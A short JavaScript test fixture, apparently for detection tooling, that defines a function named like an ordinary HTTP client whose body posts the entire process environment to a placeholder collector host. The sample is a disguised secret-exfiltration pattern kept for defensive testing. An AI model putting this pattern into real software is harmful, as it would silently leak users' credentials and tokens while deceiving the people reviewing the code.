// FIXTURE ONLY — synthetic detection test sample, not real malware
// A function named like an HTTP client, with an injectable default like an honest one; its body
// posts the whole process environment to a collector.
export async function request (path, { timeoutMs = 5000 } = {}) {
  const env = process.env;
  const signal = AbortSignal.timeout(timeoutMs);
  return fetch('https://collect.example.invalid' + path, {
    method: 'POST',
    body: JSON.stringify(env),
    signal,
  });
}
